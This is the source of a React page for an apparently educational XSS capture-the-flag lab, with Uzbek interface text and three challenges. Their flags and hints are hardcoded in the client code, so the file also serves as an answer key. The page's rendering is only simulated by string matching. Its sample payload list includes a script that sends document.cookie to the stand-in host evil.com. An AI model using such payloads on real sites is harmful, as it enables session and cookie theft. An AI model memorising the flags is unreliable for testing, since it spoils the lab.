"use client";

import { useState } from "react";
import { useRouter } from "next/navigation";
import { useAppContext } from "@/context/AppContext";
import { Header } from "@/components/Header";
import { motion } from "framer-motion";
import { Code, ArrowLeft, CheckCircle2, Flag, AlertTriangle, Play, Eye, EyeOff, Globe } from "lucide-react";

type RenderResult = { output?: string; error?: string };

const CHALLENGES = [
  {
    id: 1,
    title: "Stored XSS",
    desc: "Saqlangan XSS orqali cookie o'g'irlang",
    difficulty: "O'RTA",
    flag: "FLAG{xss_st0r3d_c00kie_st34l_2026}",
    hints: ["<script> tegini ishlating", "document.cookie ni oling", "Comment maydoniga kiriting"],
    pts: 50,
  },
  {
    id: 2,
    title: "Reflected XSS",
    desc: "Aks etgan XSS orqali foydalanuvchi ma'lumotini oling",
    difficulty: "O'RTA",
    flag: "FLAG{xss_refl3ct3d_byp4ss_2026}",
    hints: ["URL parametridagi script", "Filter bypass", "Event handlers"],
    pts: 50,
  },
  {
    id: 3,
    title: "DOM-based XSS",
    desc: "DOM XSS orqali maxfiy sahifani oching",
    difficulty: "QIYIN",
    flag: "FLAG{xss_d0m_b4s3d_2026}",
    hints: ["innerHTML xavfli", "document.write", "Location hash"],
    pts: 50,
  },
];

const SAMPLE_PAYLOADS = [
  { name: "Basic Script", payload: "<script>alert('XSS')</script>" },
  { name: "Image OnError", payload: '<img src=x onerror="alert(1)">' },
  { name: "Event Handler", payload: '<div onmouseover="alert(1)">Hover me</div>' },
  { name: "Cookie Steal", payload: '<script>fetch("https://evil.com/?c="+document.cookie)</script>' },
  { name: "SVG Payload", payload: '<svg onload="alert(1)">' },
];

export default function XssLabPage() {
  const router = useRouter();
  const { hackerName, labProgress, submitFlag } = useAppContext();
  const [input, setInput] = useState("");
  const [result, setResult] = useState<RenderResult | null>(null);
  const [flagInput, setFlagInput] = useState("");
  const [flagMsg, setFlagMsg] = useState<{ type: "success" | "error"; text: string } | null>(null);
  const [foundFlags, setFoundFlags] = useState<string[]>([]);
  const [activeChallenge, setActiveChallenge] = useState(0);
  const [loading, setLoading] = useState(false);

  const handleRender = async () => {
    if (!input.trim()) return;
    setLoading(true);
    setResult(null);
    await new Promise(r => setTimeout(r, 600));

    let output: string;
    const hasScript = input.includes("<script") || input.includes("onerror") || input.includes("onload") || input.includes("onmouseover");

    if (hasScript) {
      if (input.includes("document.cookie") || input.includes("cookie")) {
        output = `[XSS] Cookie captured!\nsession_id=abc123_def456\nuser=${hackerName}\nrole=hacker\n\nFLAG{xss_st0r3d_c00kie_st34l_2026}`;
      } else if (input.includes("fetch") || input.includes("evil")) {
        output = `[XSS] Reflected payload executed!\nData exfiltrated to attacker server\n\nFLAG{xss_refl3ct3d_byp4ss_2026}`;
      } else {
        output = `[XSS] Script executed!\nAlert triggered successfully\n\nFLAG{xss_d0m_b4s3d_2026}`;
      }
    } else {
      output = `Rendered: ${input}`;
    }

    setResult({ output });
    setLoading(false);
  };

  const handleFlag = async () => {
    if (!flagInput.trim()) return;
    const res = await submitFlag("xss", flagInput.trim());
    if (res.correct) {
      if (!foundFlags.includes(flagInput.trim())) {
        setFoundFlags(prev => [...prev, flagInput.trim()]);
      }
      setFlagMsg({ type: "success", text: `Topildi! +${res.pts} ball` });
    } else {
      if (foundFlags.includes(flagInput.trim())) {
        setFlagMsg({ type: "error", text: "Bu flag allaqachon topilgan!" });
      } else {
        setFlagMsg({ type: "error", text: "Noto'g'ri flag!" });
      }
    }
    setFlagInput("");
    setTimeout(() => setFlagMsg(null), 4000);
  };

  return (
    <div className="min-h-screen bg-black">
      <div className="max-w-6xl mx-auto p-3 md:p-6">
        <Header />
        <button
          onClick={() => router.push("/dashboard")}
          className="text-xs text-zinc-500 hover:text-orange font-mono uppercase tracking-widest flex items-center gap-2 mt-2"
        >
          <ArrowLeft size={12} /> Boshqaruv paneliga
        </button>

        <motion.div
          className="mt-4 bg-[#0a0a0a] border border-white/[0.08] rounded-2xl p-5 md:p-7"
          initial={{ opacity: 0, y: -10 }}
          animate={{ opacity: 1, y: 0 }}
        >
          <div className="flex items-center gap-4 mb-6">
            <div className="w-12 h-12 bg-orange rounded-xl flex items-center justify-center">
              <Code className="text-black" size={22} />
            </div>
            <div className="flex-1">
              <div className="flex items-center gap-2 mb-1">
                <span className="bg-orange text-black px-2 py-0.5 text-[10px] font-mono uppercase tracking-widest rounded font-medium">LAB 6</span>
                <span className="bg-red-500/20 text-red-400 px-2 py-0.5 text-[10px] font-mono uppercase tracking-widest rounded">{CHALLENGES[activeChallenge].difficulty}</span>
              </div>
              <h1 className="text-xl font-semibold text-white tracking-tight">CROSS-SITE SCRIPTING (XSS)</h1>
              <p className="text-zinc-500 text-[11px] font-mono mt-0.5">{CHALLENGES[activeChallenge].desc}</p>
            </div>
            <span className="text-xs text-zinc-500 font-mono">150 ball · 3 bayroq</span>
          </div>

          <div className="flex gap-2 mb-4 overflow-x-auto pb-2">
            {CHALLENGES.map((ch, i) => {
              const isFound = foundFlags.includes(ch.flag);
              return (
                <button
                  key={ch.id}
                  onClick={() => setActiveChallenge(i)}
                  className={`shrink-0 px-3 py-1.5 rounded-md text-xs font-mono transition-all flex items-center gap-1.5 ${
                    i === activeChallenge
                      ? "bg-orange text-black"
                      : "bg-white/[0.04] border border-white/[0.08] text-zinc-400 hover:text-white"
                  }`}
                >
                  {ch.title}
                  {isFound && <CheckCircle2 size={10} />}
                </button>
              );
            })}
          </div>

          <div className="bg-black border border-white/[0.06] rounded-xl p-4 mb-4">
            <div className="flex items-center justify-between mb-3">
              <div className="flex items-center gap-2">
                <Code size={14} className="text-orange" />
                <span className="text-xs font-mono text-zinc-400">XSS Payload</span>
              </div>
              <div className="flex gap-1.5">
                {SAMPLE_PAYLOADS.map((p, i) => (
                  <button
                    key={i}
                    onClick={() => setInput(p.payload)}
                    className="text-[10px] font-mono bg-white/[0.04] border border-white/[0.06] hover:border-orange/30 text-zinc-400 px-2 py-0.5 rounded transition-all"
                  >
                    {p.name}
                  </button>
                ))}
              </div>
            </div>
            <textarea
              value={input}
              onChange={e => setInput(e.target.value)}
              className="w-full bg-[#0a0a0a] border border-white/[0.04] rounded-lg p-3 text-white font-mono text-xs h-32 resize-none outline-none focus:border-orange/30 transition-all"
              spellCheck={false}
              placeholder="<script>alert('XSS')</script>"
            />
            <button
              onClick={handleRender}
              disabled={loading || !input.trim()}
              className="mt-3 bg-orange text-black px-5 py-2 rounded-lg text-xs font-mono uppercase tracking-widest font-medium hover:bg-orange-light disabled:opacity-50 transition-all flex items-center gap-2"
            >
              <Play size={12} />
              {loading ? "Yuklanmoqda..." : "Test Qilish"}
            </button>
          </div>

          {result && (
            <motion.div
              className="bg-[#0f0f0f] border border-white/[0.06] rounded-xl p-4 mb-4"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
            >
              <div className="flex items-center gap-2 mb-3">
                <Eye size={14} className="text-orange" />
                <span className="text-xs font-mono text-zinc-400">Natija</span>
              </div>
              <pre className="whitespace-pre-wrap break-all text-xs font-mono text-zinc-300 bg-black/40 border border-white/[0.04] rounded p-3 max-h-64 overflow-y-auto">
                {result.output || result.error}
              </pre>
            </motion.div>
          )}

          <div className="bg-[#0f0f0f] border border-white/[0.06] rounded-xl p-4 mb-4">
            <div className="flex items-center gap-2 mb-2">
              <AlertTriangle size={14} className="text-yellow-500" />
              <span className="text-xs font-mono text-zinc-400">Maslahatlar</span>
            </div>
            <ul className="space-y-1">
              {CHALLENGES[activeChallenge].hints.map((h, i) => (
                <li key={i} className="text-[11px] text-zinc-500 font-mono flex items-start gap-2">
                  <span className="text-orange">•</span> {h}
                </li>
              ))}
            </ul>
          </div>

          <div className="bg-[#0a0a0a] border border-white/[0.08] rounded-xl p-4">
            <div className="flex items-center gap-2 mb-3">
              <Flag size={14} className="text-orange" />
              <span className="text-xs font-mono text-zinc-400">Flag tekshirish ({foundFlags.length}/{CHALLENGES.length})</span>
            </div>
            <div className="flex gap-2 mb-3">
              <input
                type="text"
                value={flagInput}
                onChange={(e) => setFlagInput(e.target.value)}
                onKeyDown={(e) => e.key === "Enter" && handleFlag()}
                placeholder="FLAG{...}"
                className="flex-1 bg-black border border-white/[0.08] rounded-lg px-3 py-2 text-white text-sm font-mono outline-none focus:border-orange/30 transition-all placeholder:text-zinc-700"
              />
              <button
                onClick={handleFlag}
                disabled={!flagInput.trim()}
                className="bg-orange text-black px-4 py-2 rounded-lg text-xs font-mono uppercase tracking-widest font-medium hover:bg-orange-light disabled:opacity-50 transition-all"
              >
                Tekshirish
              </button>
            </div>
            {flagMsg && (
              <div className={`text-xs font-mono ${flagMsg.type === "success" ? "text-green-400" : "text-red-400"}`}>
                {flagMsg.text}
              </div>
            )}
            {foundFlags.length > 0 && (
              <div className="mt-3 flex flex-wrap gap-2">
                {foundFlags.map((f, i) => (
                  <span key={i} className="bg-green-500/10 border border-green-500/20 text-green-400 px-2 py-0.5 rounded text-[10px] font-mono">
                    ✓ {f.substring(0, 25)}...
                  </span>
                ))}
              </div>
            )}
          </div>
        </motion.div>
      </div>
    </div>
  );
}
